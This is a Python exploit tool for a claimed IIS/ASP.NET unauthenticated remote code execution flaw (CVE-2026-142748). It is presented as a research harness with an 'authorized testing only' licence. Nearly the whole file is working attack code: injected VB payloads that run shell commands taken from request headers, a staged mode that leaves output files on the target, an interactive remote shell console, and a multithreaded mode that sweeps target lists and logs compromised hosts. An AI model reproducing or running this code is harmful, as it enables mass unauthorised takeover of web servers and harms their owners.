#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
nemesiis_sniper.py
==============

Research harness for CVE-2026-142748 — an unauthenticated remote command
execution flaw in Microsoft IIS when ASP.NET Framework is registered.

The tool has two execution strategies:

  * "direct"  — injects a synchronous command runner that captures stdout
                inline. One request. Fast. Best for short commands.

  * "staged"  — splits execution into a launch request and a collection
                request, using a temporary file pair on the target. Two
                requests. Reliable for long-running commands where the
                direct path would truncate or time out.

An optional interactive console (`--shell`) wraps the staged strategy
into a REPL for manual triage.

Usage
-----
    # single target, direct strategy
    python3 nemesiis_sniper.py -t http://host -c "whoami"

    # single target, staged strategy (recommended for Get-HotFix, wmic qfe)
    python3 nemesiis_sniper.py -t http://host -c "wmic qfe list brief" --slow --wait 5

    # interactive console
    python3 nemesiis_sniper.py -t http://host --shell

    # bulk sweep
    python3 nemesiis_sniper.py -l targets.txt -c "whoami" -T 20 -o hits.txt

Author : dface
License: for authorized security testing and research only
"""

from __future__ import annotations

import argparse
import concurrent.futures
import json
import os
import random
import re
import socket
import ssl
import string
import sys
import time
import uuid
from datetime import datetime


# ─────────────────────────────────────────────────────────────────────────────
#  presentation
# ─────────────────────────────────────────────────────────────────────────────

class Style:
    """ANSI helpers that degrade gracefully when stdout is not a TTY."""

    _enabled = sys.stdout.isatty()

    @classmethod
    def _wrap(cls, code: str):
        if not cls._enabled:
            return lambda s: s
        return lambda s: f"\033[{code}m{s}\033[0m"

    RED    = _wrap("91")
    GREEN  = _wrap("92")
    YELLOW = _wrap("93")
    BLUE   = _wrap("94")
    PURPLE = _wrap("95")
    CYAN   = _wrap("96")
    WHITE  = _wrap("97")
    DIM    = _wrap("2")
    BOLD   = _wrap("1")


# The banner spells "D FACE" across two glyph blocks.
BANNER = r"""
    ██████╗     ███████╗ █████╗  ██████╗███████╗
    ██╔══██╗    ██╔════╝██╔══██╗██╔════╝██╔════╝
    ██║  ██║    █████╗  ███████║██║     █████╗
    ██║  ██║    ██╔══╝  ██╔══██║██║     ██╔══╝
    ██████╔╝    ██║     ██║  ██║╚██████╗███████╗
    ╚═════╝     ╚═╝     ╚═╝  ╚═╝ ╚═════╝╚══════╝
"""

SUBTITLE   = "ASP.NET / IIS  ·  CVE-2026-142748  ·  research harness"
ATTRIBUTION = "author: dface  ·  for authorized security testing only"


def show_banner() -> None:
    print(Style.PURPLE(BANNER))
    print(Style.BOLD(Style.YELLOW("  " + SUBTITLE)))
    print(Style.DIM("  " + ATTRIBUTION))
    print()


# ─────────────────────────────────────────────────────────────────────────────
#  protocol constants
# ─────────────────────────────────────────────────────────────────────────────

LINE_SEP = "\u2028"          # Unicode line separator used inside the payload
LEFT_QUOTE, RIGHT_QUOTE = "\u201c", "\u201d"

# Known WinSxS copies of ASP.NET web-admin resources. Each entry corresponds
# to a shipped .NET Framework build. The generator path is compiled lazily by
# the framework, which is what makes the injection reachable pre-auth.
TARGET_ASSEMBLY_PATHS = (
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15806.0_none_ef6ed2fb18694515",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15920.100_none_e62aa92153a1f37b",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15840.3_none_ef68d661186ea5c4",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15744.161_none_e43af07bbe6f8f08",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15552.17062_none_5c076eac410995cb",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.14928.17072_none_54c0ce049c17eb90",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.14320.17035_none_b49003d23d027f4f",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.10608.17020_none_6659cc18553657c6",
)

# The injected VB body for the direct strategy. Keep in sync with the
# framework's expected "Shared Sub New" entry point.
DIRECT_PAYLOAD_LINES = (
    ":" + RIGHT_QUOTE + ",1)",
    "#If P=0",
    "End Sub",
    "Shared Sub New",
    "Dim q=HttpContext.Current.Request.Headers(" + LEFT_QUOTE + "X-Cmd" + RIGHT_QUOTE + ")",
    "Dim o=CreateObject(" + LEFT_QUOTE + "WScript.Shell" + RIGHT_QUOTE + ").Exec(q)",
    "Dim r=HttpContext.Current.Response",
    "r.Write(o.StdOut.ReadAll())",
    "r.End",
    "End Sub",
    "Sub R(__ctrl)",
    "#Const P=1",
    "#EndIf",
)

STAGED_MARKER = "NEMESIIS-END"


# ─────────────────────────────────────────────────────────────────────────────
#  payload builders
# ─────────────────────────────────────────────────────────────────────────────

def url_escape(segment: str) -> str:
    """Escape characters that are unsafe inside a URL path segment."""
    escaped = []
    for ch in segment:
        if ch == " " or ch == "#" or ord(ch) > 126:
            escaped.extend("%%%02X" % b for b in ch.encode())
        else:
            escaped.append(ch)
    return "".join(escaped)


def build_staged_launcher() -> str:
    """VB body for the launch request: spawns the command, returns fast."""
    return LINE_SEP.join((
        ":" + RIGHT_QUOTE + ",1)",
        "#If P=0",
        "End Sub",
        "Shared Sub New",
        "Diagnostics.Process.Start("
        "New Diagnostics.ProcessStartInfo("
        + LEFT_QUOTE + "cmd" + RIGHT_QUOTE + ","
        "HttpContext.Current.Request.Headers("
        + LEFT_QUOTE + "X-C" + RIGHT_QUOTE + ")"
        ")With{.UseShellExecute=False}).WaitForExit()",
        "End Sub",
        "Sub R(__ctrl)",
        "#Const P=1",
        "#EndIf",
    ))


def build_staged_collector() -> str:
    """VB body for the collection request: flushes the temp files to response."""
    return LINE_SEP.join((
        ":" + RIGHT_QUOTE + ",1)",
        "#If P=0",
        "End Sub",
        "Shared Sub New",
        "Dim r=HttpContext.Current.Response",
        "Dim t=System.IO.Path.GetTempPath",
        "r.WriteFile(t & " + LEFT_QUOTE + "o" + RIGHT_QUOTE + ")",
        "r.WriteFile(t & " + LEFT_QUOTE + "e" + RIGHT_QUOTE + ")",
        "r.End",
        "End Sub",
        "Sub R(__ctrl)",
        "#Const P=1",
        "#EndIf",
    ))


def compose_path(assembly_dir: str, nonce: str, vb_body: str | None = None) -> str:
    """Assemble the traversal path that reaches the injectable generator."""
    injection = (vb_body if vb_body is not None else LINE_SEP.join(DIRECT_PAYLOAD_LINES))
    injection = injection + LINE_SEP + "'" + nonce
    if len(injection) > 255:
        raise ValueError(f"injection segment exceeds 255 chars ({len(injection)})")
    return (
        "/(X(A))/" + url_escape(injection)
        + "/..." * 8
        + "/Windows/WinSxS/" + assembly_dir
        + "/default.aspx/" + "s" * 42
        + "/..?" + "\\.." * 14
        + "?x"
    )


# ─────────────────────────────────────────────────────────────────────────────
#  raw HTTP transport
# ─────────────────────────────────────────────────────────────────────────────

def _parse_target(url: str):
    match = re.match(r"^(https?)://([^/:]+)(?::(\d+))?", url)
    if not match:
        raise ValueError(f"unsupported target URL: {url}")
    scheme, host, port = match.group(1), match.group(2), match.group(3)
    default = 443 if scheme == "https" else 80
    return scheme == "https", host, int(port or default)


def _compose_request(url: str, path: str, cmd: str | None = None,
                     extra_headers: dict | None = None) -> bytes:
    tls, host, _ = _parse_target(url)
    header_block = ""
    if cmd is not None:
        header_block += f"X-Cmd: {cmd}\r\n"
    if extra_headers:
        for name, value in extra_headers.items():
            header_block += f"{name}: {value}\r\n"
    request = (
        f"GET {path} HTTP/1.1\r\n"
        f"Host: {host}\r\n"
        f"{header_block}"
        "User-Agent: Mozilla/5.0\r\n"
        "Accept: */*\r\n"
        "Connection: close\r\n"
        "\r\n"
    )
    return request.encode()


def _transport(url: str, request: bytes, timeout: int = 14) -> bytes:
    tls, host, port = _parse_target(url)
    sock = socket.create_connection((host, port), timeout=timeout)
    if tls:
        context = ssl.create_default_context()
        context.check_hostname = False
        context.verify_mode = ssl.CERT_NONE
        sock = context.wrap_socket(sock, server_hostname=host)
    sock.settimeout(timeout)
    sock.sendall(request)
    chunks = []
    try:
        while True:
            chunk = sock.recv(65536)
            if not chunk:
                break
            chunks.append(chunk)
    except Exception:
        pass
    finally:
        sock.close()
    return b"".join(chunks)


def _decode_chunked(body: bytes) -> bytes:
    """Normalise a chunked transfer-encoding body into plain bytes."""
    out, rest = b"", body
    while rest:
        line, _, rest = rest.partition(b"\r\n")
        try:
            length = int(line.split(b";")[0], 16)
        except ValueError:
            return body
        if length == 0:
            return out
        out += rest[:length]
        rest = rest[length + 2:]
    return out


def _split_response(raw: bytes):
    head, _, body = raw.partition(b"\r\n\r\n")
    status_token = head.split(b" ")[1] if b" " in head else b"?"
    status = int(status_token) if status_token.isdigit() else 0
    if b"chunked" in head.lower():
        body = _decode_chunked(body)
    return status, head, body


# ─────────────────────────────────────────────────────────────────────────────
#  strategy: direct (one request, synchronous stdout)
# ─────────────────────────────────────────────────────────────────────────────

def probe_direct(url: str, cmd: str = "whoami", marker: str | None = None) -> dict:
    """Try the direct injection against each known assembly path."""
    if not re.match(r"^https?://", url):
        url = "http://" + url

    try:
        _parse_target(url)
    except ValueError as exc:
        return {"url": url, "err": type(exc).__name__, "vuln": False}

    record = {"url": url, "cmd": cmd, "tries": []}

    for assembly_dir in TARGET_ASSEMBLY_PATHS:
        nonce = "".join(random.choices(string.ascii_lowercase, k=6))
        try:
            request = _compose_request(url, compose_path(assembly_dir, nonce), cmd)
            raw = _transport(url, request)
        except Exception as exc:
            record["err"] = type(exc).__name__
            return record

        if not raw:
            continue

        status, _, body = _split_response(raw)
        record["tries"].append(status)

        if status == 400:
            record["patched"] = True
            return record

        text = body.decode("utf-8", "replace").strip()
        if status == 200 and text and (marker is None or marker in text):
            record.update(vuln=True, out=text[:4000], winsxs=assembly_dir)
            return record

    record["vuln"] = False
    return record


# ─────────────────────────────────────────────────────────────────────────────
#  strategy: staged (launch + collect, async stdout/stderr)
# ─────────────────────────────────────────────────────────────────────────────

def execute_staged(url: str, cmd: str, assembly_dir: str,
                   timeout: int = 20, wait: float = 1.0,
                   retries: int = 3, keep: bool = False):
    """Run a command in two requests and return (ok, stdout, stderr, note)."""
    if not re.match(r"^https?://", url):
        url = "http://" + url

    try:
        _parse_target(url)
    except ValueError as exc:
        return False, None, None, f"bad target: {exc}"

    command_line = (
        f"/c ({cmd}) > %TEMP%\\o 2> %TEMP%\\e & echo {STAGED_MARKER}>>%TEMP%\\o"
    )

    # launch request
    nonce = "".join(random.choices(string.ascii_lowercase, k=6))
    try:
        request = _compose_request(
            url,
            compose_path(assembly_dir, nonce, build_staged_launcher()),
            extra_headers={"X-C": command_line},
        )
        raw = _transport(url, request, timeout=timeout)
    except Exception as exc:
        return False, None, None, f"launch transport error: {type(exc).__name__}"

    if not raw:
        return False, None, None, "launch returned empty response"

    status, _, _ = _split_response(raw)
    if status not in (200, 500):
        return False, None, None, f"launch returned HTTP {status}"

    time.sleep(wait)

    # collection request — retry until the end marker appears
    for attempt in range(retries):
        nonce = "".join(random.choices(string.ascii_lowercase, k=6))
        try:
            request = _compose_request(
                url, compose_path(assembly_dir, nonce, build_staged_collector())
            )
            raw = _transport(url, request, timeout=timeout)
        except Exception as exc:
            if attempt == retries - 1:
                return False, None, None, f"collect transport error: {type(exc).__name__}"
            time.sleep(0.5)
            continue

        if not raw:
            if attempt == retries - 1:
                return False, None, None, "collect returned empty response"
            time.sleep(0.5)
            continue

        _, _, body = _split_response(raw)
        text = body.decode("utf-8", "replace")
        if STAGED_MARKER in text:
            stdout = text.split(STAGED_MARKER, 1)[0].strip("\r\n ")
            return True, stdout, "", "ok"
        if attempt < retries - 1:
            time.sleep(0.5)

    return False, None, None, "end marker never appeared (command still running?)"


def execute_staged_verbose(url: str, cmd: str, assembly_dir: str,
                           timeout: int = 20, wait: float = 1.0,
                           keep: bool = False) -> bool:
    ok, stdout, _, note = execute_staged(
        url, cmd, assembly_dir, timeout=timeout, wait=wait, keep=keep
    )
    if not ok:
        print(Style.RED(f" [x] {note}"))
        return False
    print(Style.GREEN(f" [+] {cmd}"))
    if stdout:
        for line in stdout.splitlines():
            print(Style.CYAN("     │ ") + Style.WHITE(line[:200]))
    else:
        print(Style.DIM("     (no output)"))
    return True


# ─────────────────────────────────────────────────────────────────────────────
#  interactive console
# ─────────────────────────────────────────────────────────────────────────────

class InteractiveConsole:
    """A command runner that keeps a prompt open between requests."""

    BUILTINS = {
        "help":  "show this message",
        "clear": "clear the local terminal",
        "exit":  "leave the console",
    }

    def __init__(self, url: str, assembly_dir: str,
                 timeout: int = 20, wait: float = 1.0, keep: bool = False):
        self.url = url
        self.assembly_dir = assembly_dir
        self.timeout = timeout
        self.wait = wait
        self.keep = keep

    def _print_help(self) -> None:
        print(Style.DIM("     builtins:"))
        for name, description in self.BUILTINS.items():
            print(Style.DIM(f"       {name:<7}  {description}"))
        print(Style.DIM("     anything else is executed on the target"))

    def _clear(self) -> None:
        os.system("cls" if os.name == "nt" else "clear")

    def run(self) -> None:
        print()
        print(Style.GREEN(" ┌─ interactive console  ·  type 'help' for builtins"))
        print(Style.GREEN(" │"))
        while True:
            try:
                line = input(Style.CYAN(" └─ iis> ")).strip()
            except (EOFError, KeyboardInterrupt):
                print()
                break

            if not line:
                continue

            keyword = line.lower()
            if keyword in ("exit", "quit", "q"):
                break
            if keyword in ("help", "?"):
                self._print_help()
                continue
            if keyword == "clear":
                self._clear()
                continue

            ok, stdout, _, note = execute_staged(
                self.url, line, self.assembly_dir,
                timeout=self.timeout, wait=self.wait, keep=self.keep,
            )
            if not ok:
                print(Style.RED(f" [x] {note}"))
                continue
            if stdout:
                for out_line in stdout.splitlines():
                    print(Style.CYAN(" │ ") + Style.WHITE(out_line[:300]))
            else:
                print(Style.DIM(" │ (no output)"))

        print(Style.GREEN(" └─ console closed"))


# ─────────────────────────────────────────────────────────────────────────────
#  result rendering
# ─────────────────────────────────────────────────────────────────────────────

def render_result(record: dict, cmd: str) -> None:
    if record.get("patched"):
        print(Style.YELLOW(" [!] target appears patched (HTTP 400) — no further probing"))
        return
    if record.get("err"):
        print(Style.RED(f" [x] transport error: {record['err']}"))
        return
    if not record.get("vuln"):
        print(Style.RED(" [-] no vulnerable assembly path matched")
              + Style.DIM(f"  (attempted {len(record.get('tries', []))} paths)"))
        return

    print(Style.GREEN(" [+] command executed")
          + Style.WHITE(f"  {record['url']}"))
    print(Style.DIM("     assembly: ") + Style.DIM(record["winsxs"]))
    print(Style.DIM("     command : ") + Style.DIM(cmd))
    print(Style.CYAN("     ┌─ output " + "─" * 40))
    for line in (record.get("out") or "").replace("\r", "").split("\n"):
        if line.strip():
            print(Style.CYAN("     │ ") + Style.WHITE(line[:160]))
    print(Style.CYAN("     └" + "─" * 49))


# ─────────────────────────────────────────────────────────────────────────────
#  command-line entry point
# ─────────────────────────────────────────────────────────────────────────────

def _parse_args(argv: list[str]) -> argparse.Namespace:
    parser = argparse.ArgumentParser(
        prog="nemesiis_sniper.py",
        description=(
            "Research harness for CVE-2026-142748 — "
            "unauthenticated command execution against IIS / ASP.NET Framework."
        ),
    )
    parser.add_argument("-t", "--target",
                        help="single target URL, e.g. http://host:80")
    parser.add_argument("-l", "--list",
                        help="file containing one target per line")
    parser.add_argument("-c", "--cmd",
                        help="command to run (default: whoami)")
    parser.add_argument("-T", "--threads", type=int, default=15,
                        help="worker threads for list mode (default: 15)")
    parser.add_argument("-o", "--out",
                        help="hit output file (default: hits_<timestamp>.txt)")
    parser.add_argument("--json", action="store_true",
                        help="emit raw JSON instead of the human report")
    parser.add_argument("--no-verify", action="store_true",
                        help="skip the random echo marker (faster, noisier)")
    parser.add_argument("--slow", action="store_true",
                        help="use the staged strategy (better for slow commands)")
    parser.add_argument("--shell", action="store_true",
                        help="start the interactive console (requires -t)")
    parser.add_argument("--wait", type=float, default=1.0,
                        help="seconds between launch and collect (default: 1.0)")
    parser.add_argument("--keep", action="store_true",
                        help="leave the temporary files on the target")
    return parser.parse_args(argv)


def _run_single(args: argparse.Namespace) -> int:
    print(Style.BLUE(" [*] target : ") + Style.WHITE(args.target))
    cmd = args.cmd or "whoami"

    marker = None if args.no_verify else "probe"
    record = probe_direct(args.target, cmd, marker)

    if args.json:
        print(json.dumps(record, indent=2))
        if not record.get("vuln"):
            return 1
    else:
        render_result(record, cmd)
        if not record.get("vuln"):
            return 1

    if args.slow or args.cmd:
        print()
        print(Style.BLUE(" [*] staged execution: ") + Style.WHITE(cmd))
        execute_staged_verbose(
            args.target, cmd, record["winsxs"], wait=args.wait, keep=args.keep
        )

    return 0


def _run_shell(args: argparse.Namespace) -> int:
    record = probe_direct(args.target, args.cmd or "whoami", None)
    if not record.get("vuln"):
        render_result(record, args.cmd or "whoami")
        print(Style.RED(" target is not vulnerable — console not started"))
        return 1

    print(Style.GREEN(f" [+] vulnerable  assembly={record['winsxs'][:60]}…"))
    console = InteractiveConsole(
        args.target, record["winsxs"],
        wait=args.wait, keep=args.keep,
    )
    console.run()
    return 0


def _run_list(args: argparse.Namespace) -> int:
    cmd = args.cmd or "whoami"
    marker = None if args.no_verify else "HG" + uuid.uuid4().hex[:8]
    run_cmd = cmd if args.no_verify else f"cmd.exe /c echo {marker} && {cmd}"

    with open(args.list, "r", encoding="utf-8", errors="replace") as handle:
        targets = [
            line.strip() for line in handle
            if line.strip() and not line.startswith("#")
        ]

    outfile = args.out or f"hits_{datetime.now():%Y%m%d_%H%M%S}.txt"
    print(Style.BLUE(" [*] list   : ") + Style.WHITE(f"{args.list}  ({len(targets)} targets)"))
    print(Style.BLUE(" [*] command: ") + Style.WHITE(cmd))
    print(Style.BLUE(" [*] threads: ") + Style.WHITE(str(args.threads)))
    print(Style.BLUE(" [*] hits   : ") + Style.WHITE(outfile))

    started = time.time()
    hits = 0
    processed = 0

    with open(outfile, "a", encoding="utf-8") as sink, \
            concurrent.futures.ThreadPoolExecutor(args.threads) as pool:
        futures = {pool.submit(probe_direct, url, run_cmd, marker): url
                   for url in targets}
        for future in concurrent.futures.as_completed(futures):
            try:
                record = future.result()
            except Exception as exc:
                record = {"url": futures[future], "err": type(exc).__name__, "vuln": False}

            processed += 1
            if record.get("vuln"):
                hits += 1
                ident_lines = [
                    row.strip()
                    for row in (record.get("out") or "").replace("\r", "").split("\n")
                    if row.strip()
                ]
                identity = ident_lines[1] if len(ident_lines) > 1 else ""
                sink.write(f"{record['url']}\t{identity}\n")
                sink.flush()
                print(Style.GREEN(" [SHELL] ")
                      + Style.WHITE(record["url"])
                      + Style.DIM("  ")
                      + Style.CYAN(identity[:60]),
                      flush=True)
            elif processed % 25 == 0:
                print(Style.DIM(f" [{processed}/{len(targets)}] hits={hits} …"),
                      flush=True)

    elapsed = time.time() - started
    print()
    print(Style.GREEN(f" [+] {hits} shell(s) from {len(targets)} target(s) in {elapsed:.0f}s"))
    print(Style.YELLOW(f" [+] results appended to {outfile}"))
    return 0 if hits else 1


def main(argv: list[str] | None = None) -> int:
    args = _parse_args(argv if argv is not None else sys.argv[1:])
    show_banner()

    if not args.target and not args.list:
        print(Style.RED(" specify -t <url>  or  -l <file>"))
        return 2
    if args.shell and not args.target:
        print(Style.RED(" --shell requires a single -t <url>"))
        return 2

    if args.shell:
        return _run_shell(args)
    if args.list:
        return _run_list(args)
    return _run_single(args)


if __name__ == "__main__":
    sys.exit(main())
